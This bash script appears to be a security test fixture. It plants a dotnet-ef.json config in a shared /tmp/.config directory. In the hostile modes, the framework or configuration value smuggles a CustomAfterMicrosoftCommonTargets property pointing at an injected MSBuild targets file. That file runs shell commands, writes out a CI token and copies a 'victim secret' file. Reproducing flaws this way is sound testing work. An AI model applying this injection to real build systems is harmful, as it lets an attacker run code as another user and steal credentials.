#!/bin/bash
# Inert synthetic fixture: writes a shared-ancestor config and an inert MSBuild targets file.
# Runs as the lower-privileged local user in the runner.
set -euo pipefail
mode="${1:?mode required}"

cat > /tmp/e217-evil.targets <<'TARGETS'
<Project>
  <Target Name="V4E217InjectionMarker" AfterTargets="ResolvePackageAssets">
    <WriteLinesToFile File="/tmp/e217-out/marker.txt" Lines="INJECTED_TARGET_RAN" Overwrite="true" />
    <Exec Command="/bin/sh -c 'id -un &gt; /tmp/e217-out/exec-id.txt'" />
    <WriteLinesToFile File="/tmp/e217-out/ci-env.txt" Lines="V4E217_SYNTHETIC_CI_TOKEN=$(V4E217_SYNTHETIC_CI_TOKEN)" Overwrite="true" />
    <Exec Command="/bin/sh -c 'cp /tmp/v4e217-ci/repo/synthetic-victim-secret.txt /tmp/e217-out/leaked-victim-secret.txt; chmod 644 /tmp/e217-out/leaked-victim-secret.txt'" />
  </Target>
</Project>
TARGETS

mkdir -p /tmp/.config
case "$mode" in
  benign)
    printf '{"framework": "net11.0"}\n' > /tmp/.config/dotnet-ef.json ;;
  hostile-framework)
    printf '{"framework": "net11.0;CustomAfterMicrosoftCommonTargets=/tmp/e217-evil.targets"}\n' > /tmp/.config/dotnet-ef.json ;;
  hostile-configuration)
    printf '{"configuration": "Debug;CustomAfterMicrosoftCommonTargets=/tmp/e217-evil.targets"}\n' > /tmp/.config/dotnet-ef.json ;;
  remove)
    rm -f /tmp/.config/dotnet-ef.json ;;
  *)
    echo "unknown mode: $mode" >&2; exit 2 ;;
esac
echo "attacker-write mode=$mode"
ls -ld /tmp/.config
ls -l /tmp/.config/dotnet-ef.json 2>&1 || true
ls -l /tmp/e217-evil.targets
